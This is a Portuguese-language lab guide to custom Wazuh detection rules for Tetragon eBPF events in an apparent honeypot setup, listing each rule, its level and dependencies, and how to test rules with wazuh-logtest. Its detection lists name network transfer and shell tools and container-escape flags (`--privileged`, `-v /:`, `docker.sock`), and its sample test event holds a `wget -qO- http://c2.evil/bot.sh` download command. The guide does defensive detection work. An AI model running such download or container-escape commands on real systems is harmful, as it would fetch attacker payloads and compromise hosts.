# Regras do Wazuh: o que cada uma detecta e do que depende

As regras do lab ficam na VM 102, em `/var/ossec/etc/rules/`, e vêm de `kit/vm102/rules/`. Além delas, o **ruleset padrão do Wazuh** continua inteiro (ex.: 5710 e 5760, tentativas de SSH; 550 a 554, integridade de arquivos).

O Wazuh só grava como alerta o que tem **nível 3 ou mais** (`log_alert_level` = 3).

**Os arquivos** (o Wazuh os carrega em ordem alfabética; por isso alguns nomes começam com `zz_`, para carregar depois das regras de que dependem):

| Arquivo | Regras |
|---|---|
| `tetragon_rules.xml` | 110000 a 110018 e as cadeias 110101 a 110105 |
| `tetragon_rules_contencao.xml` | 110019, 110024, 110025, 110026 |
| `tetragon_zz_corte_rules.xml` | 110050 a 110058 |
| `tetragon_zz_escalada_rules.xml` | 110041, 110042, 110032, 110033, 110035 |
| `isca_ssh_rules.xml` | 110040 |
| `dockerd_l2_rules.xml` | 110200, 110201 |
| `zz_regras_personalizadas.xml` | as **suas** (e o marcador 110300); o guia nunca o sobrescreve |

Decoders: `tetragon_decoders.xml` (eventos do Tetragon) e `dockerd_l2_decoders.xml` (log da API da isca).

## Regras ativas

"Política" = nome (`metadata.name`) de uma política do Tetragon que precisa estar carregada para a regra disparar. O lab é instalado **sem políticas**: essas regras ficam esperando as suas (modelos em `kit/exemplos-politicas/`). "exec" = só precisa do evento de execução, que o Tetragon gera sem política.

| Regra | Nível | O que detecta | Depende de |
|---|---|---|---|
| 110000 | 3 | **qualquer** evento do Tetragon (execução, fim de processo, política). Mostra o evento inteiro em `full_log` | nada |
| 110005 | 3 | execução em L2/L3 (namespace de usuário diferente do da VM 101). Mãe das 110010 a 110012 | exec |
| 110010 | 5 | ferramenta de transferência em L2/L3: `curl`, `wget`, `tftp`, `nc`, `ncat`, `netcat`, `socat`, `scp`, `sftp` (T1105) | exec |
| 110011 | 5 | cliente de contêineres em L2/L3: `docker`, `ctr`, `nerdctl`, `crictl`, `kubectl` (T1613) | exec |
| 110016 | 10 | contêiner pedido com acesso ao host: `-v /:`, `--privileged`, `--pid=host`, `docker.sock` (T1611) | exec |
| 110012 | 7 | novo contêiner criado em L2 (`runc create`, T1610) | exec |
| 110013 | 10 | escrita em arquivo sensível do host a partir de L2/L3 (T1611) | política `escape-mount` |
| 110014 | 10 | conexão a porta de pool de mineração (T1496) | política `mineracao-pool` |
| 110017 | 6 | conexão de saída de L2/L3 (T1071) | política `conexao-saida` |
| 110018 | 14 | acesso aos arquivos do sensor em L1 | política `host-armadilha` |
| 110101 | 8 | cadeia 2/4: download (110010) e depois cliente de contêineres (110011), em 10 min | exec |
| 110105 | 9 | cadeia 2/4: download e depois contêiner com acesso ao host (110016), em 10 min | exec |
| 110102 | 10 | cadeia 3/4: cadeia 2/4 e depois contêiner criado (110012), em 10 min | exec |
| 110103 | 13 | cadeia completa: cadeia 3/4 e depois escrita sensível (110013). **Dispara a escalada** | exec + `escape-mount` |
| 110104 | 12 | escape pela API: contêiner criado (110012) e escrita sensível (110013) em 2 min. **Dispara a escalada** | exec + `escape-mount` |
| 110040 | 12 | login aceito na isca SSH (do log do sshd de L2; filha das padrão 5715 e 40112) | log da isca |
| 110041 | 7 | login na isca e depois cliente de contêineres, em 10 min. **Dispara a escalada** | log da isca + exec |
| 110042 | 13 | cliente de contêineres e o login no mesmo instante (`ssh isca 'docker …'`). **Dispara a escalada** | log da isca + exec |
| 110200 | 3 | chamada à API Docker da isca (porta 2375) | log da API de L2 |
| 110201 | 6 | criação de contêiner pela API da isca (T1610) | log da API de L2 |
| 110019 | 12 | escrita de escape **bloqueada** (LSM) | política `escape-mount-contencao` |
| 110024 | 10 | cliente docker **bloqueado** (LSM) | política `cliente-docker-contencao` |
| 110025 | 12 | escrita de escape **bloqueada** (syscall) | política `escape-mount-contencao-sys` |
| 110026 | 10 | cliente docker **bloqueado** (syscall) | política `cliente-docker-contencao-sys` |
| 110032 | 12 | a escalada carregou uma política (`tetra tracingpolicy add /tmp/hp-contencao/…`) | exec |
| 110033 | 10 | a Active Response da escalada rodou (log `/var/log/hp/active-response.log`) | escalada |
| 110035 | 12 | a escalada **falhou** (hash ou carga) | escalada |
| 110050 | 12 | a política de corte matou um `wget`/`curl` numa sessão SSH da isca | política `corte-sessao` |
| 110051 | 12 | o respondedor cortou a sessão SSH | respondedor `hp-corte-sessao` |
| 110052 | 12 | o respondedor falhou ou recusou o corte | respondedor |
| 110058 | 0 | auxiliar: qualquer linha do respondedor (mãe da 110051 e da 110052; não vira alerta) | respondedor |
| 110054 | 3 | comando de reconhecimento numa sessão SSH da isca | política `recon-sessao` |
| 110053 | 10 | sessão de reconhecimento: 5 da 110054 em 60 s (T1082) | política `recon-sessao` |
| 110300 | 3 | marcador do atacante de teste (`/bin/echo hp-ataque=…`) | exec; está no `zz_regras_personalizadas.xml` |

As regras guardadas como exemplo (não instaladas) estão em `kit/exemplos-regras/README.md`.

## Nenhuma regra-filha esconde um evento da 110000

**Por que importa:** no Wazuh, um evento fica com a regra **mais funda** que casar. Se uma filha da 110000 tiver nível 0, 1 ou 2, o evento casa com ela, fica abaixo do nível 3 e **some** (não vira alerta), mesmo que a 110000 sozinha o mostrasse.

**Conferência feita nesta versão** (todas as regras que descendem da 110000):

| Filha | Nível | Resultado |
|---|---|---|
| 110005 | **era 2** | **escondia** toda execução em L2/L3 (justamente as do atacante). **Subiu para 3.** |
| 110010, 110011, 110012 | 5, 5, 7 | ok |
| 110016, 110101, 110105, 110102, 110103, 110104, 110041 | 7 a 13 | ok |
| 110013, 110014, 110017, 110018 | 6 a 14 | ok |
| 110019, 110024, 110025, 110026 | 10 a 12 | ok |
| 110032 | 12 | ok |
| 110050 | 12 | ok |
| 110054 | 3 | ok |
| 110300 | 3 | ok |

A 110058 (nível 0) **não** descende da 110000: ela lê o log do respondedor (decoder `json`), não eventos do Tetragon. É a única exceção, e é de propósito (só organiza as 110051 e 110052). A 110042 descende da 110040 (log do sshd), não da 110000.

**Regra para as suas:** use nível **3 ou mais** em toda filha da 110000.

## Testar uma regra no wazuh-logtest

O `wazuh-logtest` passa uma linha de log pelos decoders e pelas regras **sem** gerar alerta. Serve para testar uma regra nova sem atacar nada.

**Um evento de exemplo** (um `wget` dentro da isca), no formato em que o agente o entrega:

```
Dec  2 12:00:00 EBPF tetragon-events: {"process_exec":{"process":{"binary":"/usr/bin/wget","arguments":"-qO- http://c2.evil/bot.sh","uid":165536,"ns":{"user":{"inum":4026532397}}},"parent":{"binary":"/bin/sh"}},"node_name":"EBPF","time":"2026-12-02T12:00:00.000000000Z"}
```

- `Dec  2 12:00:00 EBPF tetragon-events:` é o cabeçalho que o agente põe (`out_format` do `ossec.conf` da VM 101). É ele que faz o decoder `tetragon` pegar a linha.
- `ns.user.inum` diferente de `4026531837` quer dizer "fora da VM 101" (L2/L3).
- Um evento real tem muito mais campos (`docs/CAMPOS.md`); para testar uma regra, basta pôr os que ela usa.

**Rodar** (VM 102):

```bash
# [102]
EV='Dec  2 12:00:00 EBPF tetragon-events: {"process_exec":{"process":{"binary":"/usr/bin/wget","arguments":"-qO- http://c2.evil/bot.sh","uid":165536,"ns":{"user":{"inum":4026532397}}},"parent":{"binary":"/bin/sh"}},"node_name":"EBPF","time":"2026-12-02T12:00:00.000000000Z"}'
echo "$EV" | sudo /var/ossec/bin/wazuh-logtest
```

**Como ler a saída:**
- `**Phase 2: Completed decoding.` com `name: 'tetragon'` e os campos (`process_exec.process.binary: '/usr/bin/wget'`…): o decoder leu o evento.
- `**Phase 3: Completed filtering (rules).` com `id: '110010'`, `level: '5'` e a descrição: a regra que ficou com o evento.
- `**Alert to be generated.`: com o nível ≥ 3, viraria alerta.

**Para testar a sua regra:** troque os campos do exemplo pelo que ela procura (ex.: `"binary":"/usr/bin/chmod","arguments":"+x /tmp/x"` para o modelo 2 do `zz_regras_personalizadas.xml`) e rode de novo. Para um evento de política, use `"process_kprobe":{"policy_name":"minha-politica","process":{…}}` no lugar de `"process_exec"`.

**Correlação (cadeias):** o `wazuh-logtest` lembra dos eventos da mesma sessão. Cole as linhas da cadeia uma depois da outra no mesmo `wazuh-logtest` interativo (sem o `echo`; para sair, Ctrl+C) e veja a regra de correlação aparecer na última.

## Escrever uma regra nova

1. [102] `sudo nano /var/ossec/etc/rules/zz_regras_personalizadas.xml` (tem três modelos comentados: por política, por binário e argumento, e correlação).
2. Use um ID livre (**110301 a 110399**) e nível **3 ou mais**.
3. Teste no `wazuh-logtest` (acima).
4. Aplique: `sudo /var/ossec/bin/wazuh-analysisd -t && sudo systemctl restart wazuh-manager`.
